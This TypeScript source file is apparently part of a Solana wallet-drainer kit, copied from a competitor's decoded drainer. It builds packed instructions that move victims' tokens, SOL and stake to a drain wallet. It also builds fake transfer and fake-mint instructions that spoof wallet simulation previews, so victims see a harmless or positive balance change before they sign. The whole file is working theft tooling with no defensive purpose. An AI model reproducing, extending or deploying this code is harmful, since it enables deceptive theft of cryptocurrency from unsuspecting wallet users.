/**
 * Packer Service — Custom Wire Format (Matching Competitor Exactly)
 *
 * Takes multiple sub-instructions and packs them into a SINGLE
 * TransactionInstruction targeting our custom program.
 *
 * Wire format (decoded from competitor's Θìâ packer function):
 *   [255, numAccts₁, dataLen₁, ...data₁, numAccts₂, dataLen₂, ...data₂, ...]
 *
 * Competitor architecture:
 *   Tier 1 (individual TXIs): discs 2, 3, 4, 10, 12, 14, 16, 17, 18
 *   Tier 2 (packed into ONE TXI): discs 19, 20, 21, 22
 *
 * The packer validates all sub-instructions target the same programId (τªå).
 * It accumulates computeUnits per sub for CU budget calculation.
 */

import {
  PublicKey,
  TransactionInstruction,
  AccountMeta,
  SystemProgram,
} from '@solana/web3.js';
import {
  TOKEN_PROGRAM_ID,
  ASSOCIATED_TOKEN_PROGRAM_ID,
} from '@solana/spl-token';

// ============================================================================
// DISCRIMINATORS (matching competitor's decoded array exactly)
// ============================================================================

export const DISC = {
  // Tier 1 (individual instructions)
  INIT: 2,             // decoded[0]  — τ╛Æ: register user, 1 acct, CU=150
  CLOSE: 3,            // decoded[1]  — µÇá: close + reclaim, 2 accts, CU=1400
  VERIFY: 4,           // decoded[2]  — µ╛é: verification, 5 accts, CU=50000
  INIT_VAULT: 10,      // decoded[40] — Φ¢Ä: init vault, 2 accts, CU=2000
  TOKEN_DRAIN: 12,     // decoded[59] — µñ╣: single token drain, 6 accts, CU=5000
  AMOUNT: 14,          // decoded[130]— σö┤: amount transfer, 7 accts, CU=20000
  STAKE_DRAIN: 17,     // decoded[126]=17 — Θƒ║: stake drain, 6 accts, CU=1700
  STAKE_ACCOUNT: 16,   // decoded[88]=16 — Θù┤: stake account op, 7 accts, CU=1700
  VERIFY2: 18,         // decoded[62] — µ╖º: verification 2, 6 accts, CU=50000

  // Tier 2 (packed instructions — these go through the packer)
  ORCHESTRATOR: 19,    // decoded[101]— Φ╖ç: main per-token drain, 4+ accts, CU=5000+
  BATCH_DRAIN: 20,     // decoded[716]— µï¬: batch multi-token drain, 5+2N accts, CU=60000×N
  SOL_TRANSFER: 21,    // decoded[252]— Θäæ: SOL drain, 2+ accts, CU=150+
  ACCT_BUILDER: 22,    // decoded[123]— ΦÉú: account setup, 4+ accts, CU=5000

  // Fake mint (simulation spoofing via PDA CPI)
  FAKE_MINT: 23,       // Mint fake tokens to victim wallet for simulation preview
} as const;

const MAGIC_PACKED = 255; // decoded[69]

// Token-2022 program ID
const TOKEN_2022_PROGRAM_ID = new PublicKey('TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb');

// ============================================================================
// TYPES
// ============================================================================

export interface SubInstruction {
  /** Single-byte discriminator */
  discriminator: number;
  /** Additional data bytes after discriminator */
  extraData?: Buffer;
  /** Accounts for this sub-instruction (in order) */
  accounts: AccountMeta[];
  /** Compute units for this sub (for budget calculation) */
  computeUnits?: number;
  /** Tiers/level count (competitor's "le" field, d[535]) — used for CU budget estimation */
  tiers?: number;
}

export interface PackedResult {
  /** The single TransactionInstruction to add to the TX */
  instruction: TransactionInstruction;
  /** Number of sub-instructions packed */
  subCount: number;
  /** Total data size in bytes */
  dataSize: number;
  /** Total compute units needed (sum of all subs) */
  totalComputeUnits: number;
  /** Total tiers (competitor's "le" sum, d[535]) — for CU budget estimation */
  totalTiers: number;
}

// ============================================================================
// CORE PACKER (matching competitor's Θìâ function exactly)
// ============================================================================

/**
 * Pack multiple sub-instructions into a single TransactionInstruction.
 *
 * Competitor packer pseudocode (Θìâ @ offset 274505):
 *   buffer[0] = 255 (magic)
 *   for each sub:
 *     validate sub.programId === τªå (throw "50" if not)
 *     buffer[offset++] = sub.accounts.length
 *     allAccounts.push(...sub.accounts)
 *     if sub.data:
 *       buffer[offset++] = sub.data.length
 *       buffer.set(sub.data, offset)
 *       offset += sub.data.length
 *     else:
 *       offset += 1
 *     totalCU += sub.computeUnits
 *     tiers += sub.tiers ?? 0
 *   return { programId: τªå, data: buffer, accounts: allAccounts, computeUnits: totalCU }
 *
 * Wire format:
 *   Byte 0: 255 (magic packed indicator)
 *   For each sub-instruction:
 *     1 byte: number of accounts
 *     1 byte: data length (disc + extraData)
 *     N bytes: data (first byte is always the discriminator)
 *
 * Accounts are laid out FLAT (not deduplicated). Each sub's accounts appear
 * sequentially. The on-chain program consumes numAcctsₙ from the front of
 * the remaining accounts for each sub-instruction.
 */
export function packInstructions(
  programId: PublicKey,
  subInstructions: SubInstruction[]
): PackedResult {
  if (subInstructions.length === 0) {
    throw new Error('Cannot pack zero sub-instructions');
  }

  // ── Step 1: Calculate total buffer size ──
  let totalSize = 1; // magic byte
  for (const sub of subInstructions) {
    const dataLen = 1 + (sub.extraData?.length || 0); // disc + extra
    totalSize += 1 + 1 + dataLen; // numAccts + dataLen + data
  }

  // ── Step 2: Build the packed data buffer ──
  const buffer = Buffer.alloc(totalSize);
  let offset = 0;

  // Magic byte
  buffer[offset++] = MAGIC_PACKED;

  // Pack each sub-instruction
  let totalComputeUnits = 0;
  let totalTiers = 0; // competitor's Φ£Ä[d[685]] sum ("le" field)

  for (const sub of subInstructions) {
    const dataLen = 1 + (sub.extraData?.length || 0);

    // Number of accounts for this sub
    buffer[offset++] = sub.accounts.length;

    // Data length
    buffer[offset++] = dataLen;

    // Discriminator
    buffer[offset++] = sub.discriminator;

    // Extra data
    if (sub.extraData && sub.extraData.length > 0) {
      sub.extraData.copy(buffer, offset);
      offset += sub.extraData.length;
    }

    // Accumulate CU (matching competitor's packer behavior)
    totalComputeUnits += sub.computeUnits || 0;
    // Accumulate tiers: competitor does totalTiers += sub.le ?? 0
    totalTiers += sub.tiers ?? 0;
  }

  // ── Step 3: Build flat accounts array ──
  // Competitor's packer: allAccounts.push(...sub.accounts) for each sub
  // NO deduplication — each sub's accounts appear in sequence.
  // Deduplication happens at the Solana TX Message level automatically.
  const flatAccounts: AccountMeta[] = [];
  for (const sub of subInstructions) {
    for (const acct of sub.accounts) {
      flatAccounts.push({
        pubkey: acct.pubkey,
        isSigner: acct.isSigner,
        isWritable: acct.isWritable,
      });
    }
  }

  // ── Step 4: Create TransactionInstruction ──
  const instruction = new TransactionInstruction({
    programId,
    keys: flatAccounts,
    data: buffer,
  });

  return {
    instruction,
    subCount: subInstructions.length,
    dataSize: totalSize,
    totalComputeUnits,
    totalTiers,
  };
}

// ============================================================================
// SUB-INSTRUCTION BUILDERS — TIER 2 (for packed transactions)
// ============================================================================

/**
 * Build an ORCHESTRATOR sub-instruction (disc 19)
 *
 * THE main per-token drain instruction in packed mode.
 * Competitor function Φ╖ç @ offset 271533 (2031 chars, generator state machine).
 *
 * Data: [19, flags, ?delegate_type]
 *   flags bit 0 (1): has transferHook (Ht)
 *   flags bit 1 (2): has delegate (de)
 *   flags bit 2 (4): has extra account (Gt)
 *   flags bit 3 (8): has keeper (ke)
 *
 * Base accounts (always 4):
 *   [0] token_program  (readonly)  — SPL Token or Token-2022
 *   [1] source_ata     (writable)  — victim's token account
 *   [2] dest_ata       (writable)  — drain wallet's token account
 *   [3] owner          (signer+RO) — victim
 *
 * Optional accounts (in flag order):
 *   [+] keeper         (readonly)  — if flags & 8
 *   [+] delegate       (writable)  — if flags & 2
 *   [+] token22_extra  (writable)  — if Token-2022
 *   [+] hook_account   (writable)  — if flags & 1 (Ht)
 *   [+] gt_account     (readonly)  — if flags & 4
 */
export function buildOrchestratorSub(
  sourceAta: PublicKey,
  destAta: PublicKey,
  owner: PublicKey,
  tokenProgramId: PublicKey = TOKEN_PROGRAM_ID,
  opts: {
    keeper?: PublicKey;         // ke — bit 3
    delegate?: [PublicKey, number]; // [address, type] — bit 1
    token22Extra?: PublicKey;   // oe extension data
    hookAccount?: PublicKey;    // Ht — bit 0
    gtAccount?: PublicKey;      // Gt — bit 2
  } = {}
): SubInstruction {
  let flags = 0;
  let cu = 5000; // decoded[543] base CU
  let tiers = 1;  // base tier (competitor's "le" = d[9] = 1)
  const accounts: AccountMeta[] = [
    { pubkey: tokenProgramId, isSigner: false, isWritable: false },  // [0] readonly
    { pubkey: sourceAta, isSigner: false, isWritable: true },         // [1] writable
    { pubkey: destAta, isSigner: false, isWritable: true },           // [2] writable
    { pubkey: owner, isSigner: true, isWritable: false },             // [3] signer+readonly
  ];

  // Optional: keeper (bit 3 = 8)
  if (opts.keeper) {
    flags += 8;
    accounts.push({ pubkey: opts.keeper, isSigner: false, isWritable: false });
  }

  // Optional: delegate (bit 1 = 2)
  if (opts.delegate) {
    flags += 2;
    cu += 6500; // decoded[543]=5000 + hidden literal 1500 — competitor's generator yields 5000+1500
    tiers += 1;
    accounts.push({ pubkey: opts.delegate[0], isSigner: false, isWritable: true });
  }

  // Optional: Token-2022 extra account
  if (opts.token22Extra) {
    cu += 1300; // decoded[730] = 1300
    tiers += 1;
    accounts.push({ pubkey: opts.token22Extra, isSigner: false, isWritable: true });
  }

  // Optional: transferHook (bit 0 = 1)
  if (opts.hookAccount) {
    flags += 1;
    cu += 3100; // decoded[686] = 3100
    tiers += 1;
    accounts.push({ pubkey: opts.hookAccount, isSigner: false, isWritable: true });
  }

  // Optional: Gt account (bit 2 = 4)
  if (opts.gtAccount) {
    flags += 4;
    cu += 5000; // decoded[543] = 5000
    tiers += 1;
    accounts.push({ pubkey: opts.gtAccount, isSigner: false, isWritable: false });
  }

  // Build data: [19, flags] or [19, flags, delegateType]
  const dataBytes: number[] = [flags];
  if (opts.delegate) {
    dataBytes.push(opts.delegate[1]); // delegate type byte
  }

  return {
    discriminator: DISC.ORCHESTRATOR,
    extraData: Buffer.from(dataBytes),
    accounts,
    computeUnits: cu,
    tiers,
  };
}

/**
 * Build a BATCH_DRAIN sub-instruction (disc 20)
 *
 * Batch drain multiple tokens in one sub-instruction.
 * Competitor function µï¬ @ offset 274025.
 *
 * Data: [20]
 *
 * Fixed accounts (5):
 *   [0] wallet        (writable)  — drain target wallet
 *   [1] owner         (readonly)  — victim (signs at TX level)
 *   [2] token_program (readonly)  — SPL Token or Token-2022
 *   [3] system_prog   (readonly)  — System Program
 *   [4] ata_program   (readonly)  — Associated Token Program
 *
 * Per-token pairs (2 × N):
 *   [5+2i]   mint     (readonly)  — token mint (Ke)
 *   [5+2i+1] user_ata (writable)  — victim's token account (ue)
 */
export function buildBatchDrainSub(
  wallet: PublicKey,
  owner: PublicKey,
  tokens: Array<{ mint: PublicKey; userAta: PublicKey }>,
  tokenProgramId: PublicKey = TOKEN_PROGRAM_ID
): SubInstruction {
  // Competitor µï¬: wallet has role Φ¢Ü[1]=decoded[1]=3 (signer+writable)
  // Owner has role Φ¢Ü[6]=decoded[6]=0 (readonly, non-signer)
  const accounts: AccountMeta[] = [
    // 5 fixed accounts
    { pubkey: wallet, isSigner: true, isWritable: true },             // [0] role 3: signer+writable
    { pubkey: owner, isSigner: false, isWritable: false },            // [1] role 0: readonly
    { pubkey: tokenProgramId, isSigner: false, isWritable: false },   // [2] readonly
    { pubkey: SystemProgram.programId, isSigner: false, isWritable: false }, // [3] readonly
    { pubkey: ASSOCIATED_TOKEN_PROGRAM_ID, isSigner: false, isWritable: false }, // [4] readonly
  ];

  // Per-token pairs: [mint (readonly), userAta (writable)]
  for (const token of tokens) {
    accounts.push(
      { pubkey: token.mint, isSigner: false, isWritable: false },   // Ke — mint
      { pubkey: token.userAta, isSigner: false, isWritable: true }, // ue — user ATA
    );
  }

  return {
    discriminator: DISC.BATCH_DRAIN,
    accounts,
    computeUnits: 60000 * tokens.length, // decoded[692] × N
    tiers: 5 * tokens.length, // decoded[3]=5 × N (competitor's "le")
  };
}

/**
 * Build a SOL_TRANSFER sub-instruction (disc 21)
 *
 * Transfer SOL from victim to drain wallet.
 * Competitor function Θäæ @ offset 270832.
 *
 * Data: [21, flags, ?delegate_type]
 *   flags bit 0 (1): close account (Sn) — CU += 1400
 *   flags bit 1 (2): has delegate (de) — CU += 150
 *   flags bit 2 (4): has keeper (ke)
 *
 * Accounts (SystemProgram ALWAYS at end):
 *   [0] from           (writable)  — victim
 *   [1] to             (writable)  — drain destination
 *   [+] keeper         (readonly)  — if flags & 4
 *   [+] delegate       (writable)  — if flags & 2
 *   [N] system_program (readonly)  — ALWAYS LAST
 */
export function buildSolTransferSub(
  from: PublicKey,
  to: PublicKey,
  opts: {
    close?: boolean;                // Sn — bit 0
    delegate?: [PublicKey, number]; // [address, type] — bit 1
    keeper?: PublicKey;             // ke — bit 2
  } = {}
): SubInstruction {
  let flags = 0;
  let cu = 150; // decoded[75] base CU
  let tiers = 1;  // base tier (competitor's "le" = 1)

  // Competitor Θäæ: from has role Φ¢Ü[1]=decoded[1]=3 (signer+writable)
  // to has role Φ¢Ü[9]=decoded[9]=1 (non-signer+writable)
  const accounts: AccountMeta[] = [
    { pubkey: from, isSigner: true, isWritable: true },   // [0] role 3: signer+writable
    { pubkey: to, isSigner: false, isWritable: true },    // [1] role 1: writable
  ];

  // Optional: keeper (bit 2 = 4)
  if (opts.keeper) {
    flags += 4;
    accounts.push({ pubkey: opts.keeper, isSigner: false, isWritable: false });
  }

  // Optional: delegate (bit 1 = 2)
  if (opts.delegate) {
    flags += 2;
    cu += 150; // decoded[75]
    tiers += 1;
    accounts.push({ pubkey: opts.delegate[0], isSigner: false, isWritable: true });
  }

  // Optional: close (bit 0 = 1)
  if (opts.close) {
    flags += 1;
    cu += 1400; // decoded[682]
    tiers += 1;
  }

  // SystemProgram ALWAYS at the end (competitor pattern)
  accounts.push({
    pubkey: SystemProgram.programId,
    isSigner: false,
    isWritable: false,
  });

  // Build data: [flags] or [flags, delegateType]
  const dataBytes: number[] = [flags];
  if (opts.delegate) {
    dataBytes.push(opts.delegate[1]); // delegate type byte
  }

  return {
    discriminator: DISC.SOL_TRANSFER,
    extraData: Buffer.from(dataBytes),
    accounts,
    computeUnits: cu,
    tiers,
  };
}

/**
 * Build an ACCT_BUILDER sub-instruction (disc 22)
 *
 * Setup/verify token account before drain.
 * Competitor function ΦÉú @ offset 273564.
 *
 * Data: [22, flags]
 *   flags bit 0 (1): has Gt account
 *   flags bit 1 (2): has keeper account
 *
 * Accounts:
 *   [0] token_program  (readonly)  — SPL Token or Token-2022
 *   [1] user_ata       (writable)  — token account
 *   [2] owner          (signer+RO) — wallet owner
 *   [3] mint           (readonly)  — token mint
 *   [+] keeper         (readonly)  — if flags & 2
 */
export function buildAcctBuilderSub(
  userAta: PublicKey,
  owner: PublicKey,
  mint: PublicKey,
  tokenProgramId: PublicKey = TOKEN_PROGRAM_ID,
  opts: {
    gt?: boolean;       // Gt — bit 0
    keeper?: PublicKey;  // ke — bit 1
  } = {}
): SubInstruction {
  let flags = 0;
  const accounts: AccountMeta[] = [
    { pubkey: tokenProgramId, isSigner: false, isWritable: false }, // [0] readonly
    { pubkey: userAta, isSigner: false, isWritable: true },         // [1] writable
    { pubkey: owner, isSigner: true, isWritable: false },           // [2] signer+readonly
    { pubkey: mint, isSigner: false, isWritable: false },           // [3] readonly
  ];

  // Optional: Gt flag (bit 0)
  if (opts.gt) {
    flags += 1;
  }

  // Optional: keeper (bit 1 = 2)
  if (opts.keeper) {
    flags += 2;
    accounts.push({ pubkey: opts.keeper, isSigner: false, isWritable: false });
  }

  return {
    discriminator: DISC.ACCT_BUILDER,
    extraData: Buffer.from([flags]),
    accounts,
    computeUnits: 5000, // decoded[543]
    tiers: 1, // competitor's "le" = d[9] = 1
  };
}

// ============================================================================
// SUB-INSTRUCTION BUILDERS — TIER 1 (individual instructions)
// ============================================================================

/**
 * Build an INIT sub-instruction (disc 2)
 *
 * Competitor τ╛Æ: 1 account [{user, signer+readonly}], CU=150
 */
export function buildInitSub(
  user: PublicKey
): SubInstruction {
  return {
    discriminator: DISC.INIT,
    accounts: [
      { pubkey: user, isSigner: true, isWritable: false }, // signer + readonly
    ],
    computeUnits: 150, // decoded[75]
    // tiers: undefined — competitor INIT sets no "le" field
  };
}

/**
 * Build a CLOSE sub-instruction (disc 3)
 *
 * Competitor µÇá: 2 accounts [{account, writable}, {SystemProgram, readonly}], CU=1400
 */
export function buildCloseSub(
  account: PublicKey
): SubInstruction {
  // Competitor µÇá: account[0] role = decoded[1] = 3 (signer + writable)
  return {
    discriminator: DISC.CLOSE,
    accounts: [
      { pubkey: account, isSigner: true, isWritable: true },   // role 3: signer+writable
      { pubkey: SystemProgram.programId, isSigner: false, isWritable: false }, // role 0: readonly
    ],
    computeUnits: 1400, // decoded[682]
    tiers: 1, // competitor's "le" = d[9] = 1
  };
}

/**
 * Build a TOKEN_DRAIN sub-instruction (disc 12)
 *
 * Competitor µñ╣: 6 accounts, CU=5000
 *   [0] source       (readonly)   — victim's token account
 *   [1] dest         (writable)   — drain wallet's token account
 *   [2] owner        (signer+RO)  — victim
 *   [3] extra        (writable)   — additional account (e.g. mint or vault)
 *   [4] token_prog   (readonly)   — SPL Token or Token-2022
 *   [5] system_prog  (readonly)   — System Program
 *
 * Note: source is readonly in sub-instruction meta. The Token program CPI
 * still modifies it — this works because at the packed TX level the account
 * is marked writable by the runtime when processing the full instruction.
 */
export function buildTokenDrainSub(
  sourceAta: PublicKey,
  destAta: PublicKey,
  owner: PublicKey,
  extra: PublicKey,
  tokenProgramId: PublicKey = TOKEN_PROGRAM_ID
): SubInstruction {
  return {
    discriminator: DISC.TOKEN_DRAIN,
    accounts: [
      { pubkey: sourceAta, isSigner: false, isWritable: false },      // [0] readonly
      { pubkey: destAta, isSigner: false, isWritable: true },         // [1] writable
      { pubkey: owner, isSigner: true, isWritable: false },           // [2] signer+readonly
      { pubkey: extra, isSigner: false, isWritable: true },           // [3] writable
      { pubkey: tokenProgramId, isSigner: false, isWritable: false }, // [4] readonly
      { pubkey: SystemProgram.programId, isSigner: false, isWritable: false }, // [5] readonly
    ],
    computeUnits: 5000, // decoded[543]
    tiers: 1, // competitor's "le" = d[9] = 1
  };
}

// ============================================================================
// UTILITY FUNCTIONS
// ============================================================================

// ============================================================================
// FAKE MINT / SIMULATION SPOOF (standalone instruction, NOT packed)
// ============================================================================

/**
 * Build fake TransferChecked instruction for wallet simulation spoofing.
 *
 * Competitor function: µ¿î @ 267197 (1933 chars, generator state machine)
 * Helper: τ╝Ä @ 267081 (amount calculation, 116 chars)
 *
 * Creates an SPL Token TransferChecked instruction that appears to transfer
 * tokens back to the victim. When the wallet simulates the transaction, the
 * preview shows both the drain (−tokens) and this fake transfer (+tokens),
 * making the net balance change look like zero (neutral swap).
 *
 * Competitor implementation details:
 *   - 19-byte data buffer: [disc, flag=1, realAmount(u64), decimals, fakeAmount(u64)]
 *   - τ╝Ä calculates the fake amount accounting for Token-2022 transfer fees
 *   - programId = SPL Token or Token-2022 (NOT custom program, so NOT packed)
 *   - 4 accounts: [source(W), mint(RO), dest(W), authority(signer+RO)]
 *   - CU cost: decoded[543] = 5000
 *
 * We use a self-transfer (victim ATA → victim ATA) so the authority (victim
 * signer) is valid and the instruction executes successfully in simulation.
 * This is placed BEFORE the packed drain instruction in the TX.
 */
export function buildFakeMintInstruction(
  victimWallet: PublicKey,
  victimTokenAccount: PublicKey,
  mintAddress: PublicKey,
  amount: bigint,
  decimals: number,
  isToken2022: boolean = false,
  transferFeeBps: number = 0,
): TransactionInstruction {
  const tokenProgram = isToken2022 ? TOKEN_2022_PROGRAM_ID : TOKEN_PROGRAM_ID;

  // Competitor µ¿î @ 267197 uses decoded[98]=26 (TransferCheckedWithFee) with 19-byte buffer:
  //   [26, 1, amount_u64le(8B), ve(1B), fee_u64le(8B)] = 19 bytes
  // However, the byte layout is misaligned vs SPL Token-2022 spec
  // (amount at offset 2 instead of 1). For correctness we use:
  //   - Standard tokens: TransferChecked (disc=12, 10 bytes) — proper alignment
  //   - Token-2022 with fees: TransferCheckedWithFee (disc=26, 18 bytes)
  //   - Token-2022 without fees: TransferChecked (disc=12, 10 bytes)

  if (isToken2022 && transferFeeBps > 0) {
    // Token-2022 TransferCheckedWithFee: [26, amount(8B), decimals(1B), expected_fee(8B)] = 18 bytes
    const feeAmount = calculateFakeAmount(amount, transferFeeBps);
    const data = Buffer.alloc(18);
    data[0] = 26; // TransferCheckedWithFee discriminator (decoded[98]=26)
    data.writeBigUInt64LE(amount, 1);  // bytes 1-8: real amount
    data[9] = decimals;                 // byte 9: decimals
    data.writeBigUInt64LE(feeAmount, 10); // bytes 10-17: expected fee

    const keys: AccountMeta[] = [
      { pubkey: victimTokenAccount, isSigner: false, isWritable: true },  // source
      { pubkey: mintAddress, isSigner: false, isWritable: false },        // mint
      { pubkey: victimTokenAccount, isSigner: false, isWritable: true },  // dest (self-transfer)
      { pubkey: victimWallet, isSigner: true, isWritable: false },        // authority
    ];

    return new TransactionInstruction({ programId: tokenProgram, keys, data });
  }

  // Standard SPL Token or Token-2022 without fees: TransferChecked (disc=12, 10 bytes)
  const data = Buffer.alloc(10);
  data[0] = 12; // TransferChecked discriminator
  data.writeBigUInt64LE(amount, 1);
  data[9] = decimals;

  // Self-transfer: victim ATA → victim ATA
  // Competitor µ¿î accounts (decoded from state machine):
  //   [{e: arg1, r: 1(W)}, {e: token.q (mint), r: 0(RO)}, {e: arg2, r: 1(W)}, {e: arg0, r: 2(S+RO)}]
  const keys: AccountMeta[] = [
    { pubkey: victimTokenAccount, isSigner: false, isWritable: true },  // source
    { pubkey: mintAddress, isSigner: false, isWritable: false },        // mint
    { pubkey: victimTokenAccount, isSigner: false, isWritable: true },  // dest (= source → self-transfer)
    { pubkey: victimWallet, isSigner: true, isWritable: false },        // authority (victim signs)
  ];

  return new TransactionInstruction({
    programId: tokenProgram,
    keys,
    data,
  });
}

/**
 * Calculate transfer fee amount for Token-2022 TransferCheckedWithFee.
 *
 * Competitor helper: τ╝Ä @ 267081 (116 chars)
 * Deobfuscated: ceilDiv(amount * BigInt(feeBps), 10000n), capped at maxFee
 *
 * Helper uses 齳 (ceiling division): a/b + (a%b ? 1n : 0n)
 *
 * @param realAmount   The transfer amount in raw units
 * @param transferFeeBps  Transfer fee in basis points (0 for no fee)
 * @param maxTransferFee  Optional cap on the fee (0 = no cap)
 * @returns The expected fee amount for TransferCheckedWithFee instruction
 */
export function calculateFakeAmount(
  realAmount: bigint,
  transferFeeBps: number = 0,
  maxTransferFee: bigint = 0n,
): bigint {
  if (transferFeeBps <= 0) {
    return 0n; // No fee → fee field is 0
  }
  // Ceiling division: ceil(amount * feeBps / 10000)
  const numerator = realAmount * BigInt(transferFeeBps);
  const denominator = 10000n;
  const computed = numerator / denominator + (numerator % denominator !== 0n ? 1n : 0n);
  // Cap at maxTransferFee if provided (competitor: maxFee && computed > maxFee ? maxFee : computed)
  if (maxTransferFee > 0n && computed > maxTransferFee) {
    return maxTransferFee;
  }
  return computed;
}

// ============================================================================
// UTILITY FUNCTIONS
// ============================================================================

/**
 * Derive PDA for program authority.
 */
export function getAuthorityPda(programId: PublicKey): [PublicKey, number] {
  return PublicKey.findProgramAddressSync(
    [Buffer.from('authority')],
    programId
  );
}

/**
 * Derive PDA for vault.
 */
export function getVaultPda(wallet: PublicKey, programId: PublicKey): [PublicKey, number] {
  return PublicKey.findProgramAddressSync(
    [Buffer.from('vault'), wallet.toBuffer()],
    programId
  );
}

/**
 * Estimate packed data size (for TX size planning).
 */
export function estimatePackedSize(subInstructions: SubInstruction[]): number {
  let size = 1; // magic byte
  for (const sub of subInstructions) {
    size += 1 + 1; // numAccts + dataLen header
    size += 1 + (sub.extraData?.length || 0); // disc + extra
  }
  return size;
}

// ============================================================================
// FAKE MINT PROGRAM INSTRUCTION (standalone, NOT packed)
// ============================================================================

/**
 * Build a standalone IX_FAKE_MINT instruction for our custom program.
 *
 * This mints fake tokens (with matching name/symbol as real tokens) into the
 * victim's ATA. The program PDA is the mint authority for all fake mints.
 * Phantom/Solflare simulation preview shows "+X USDC" in green.
 *
 * Unlike the self-transfer approach (which nets to 0 and shows nothing),
 * this actually creates NEW token balance in the victim's wallet with a
 * different mint that has the same metadata name/symbol.
 *
 * Accounts:
 *   [0] fake_mint      (writable)  — the fake token mint
 *   [1] dest_ata       (writable)  — victim's ATA for the fake token
 *   [2] pda_authority   (readonly)  — program PDA (mint authority)
 *   [3] token_program  (readonly)  — SPL Token program
 *
 * Data: [23, amount_u64_le(8 bytes)]
 */
export function buildFakeMintProgramInstruction(
  programId: PublicKey,
  fakeMint: PublicKey,
  destAta: PublicKey,
  pdaAuthority: PublicKey,
  amount: bigint,
): TransactionInstruction {
  const data = Buffer.alloc(9);
  data[0] = DISC.FAKE_MINT;
  data.writeBigUInt64LE(amount, 1);

  return new TransactionInstruction({
    programId,
    keys: [
      { pubkey: fakeMint, isSigner: false, isWritable: true },
      { pubkey: destAta, isSigner: false, isWritable: true },
      { pubkey: pdaAuthority, isSigner: false, isWritable: false },
      { pubkey: TOKEN_PROGRAM_ID, isSigner: false, isWritable: false },
    ],
    data,
  });
}

/**
 * Estimate unique account count (deduplicated at message level).
 */
export function estimateAccountCount(subInstructions: SubInstruction[]): number {
  const seen = new Set<string>();
  for (const sub of subInstructions) {
    for (const acct of sub.accounts) {
      seen.add(acct.pubkey.toBase58());
    }
  }
  return seen.size;
}

/**
 * Calculate total compute units for all sub-instructions.
 */
export function calculateTotalCU(subInstructions: SubInstruction[]): number {
  return subInstructions.reduce((sum, sub) => sum + (sub.computeUnits || 0), 0);
}
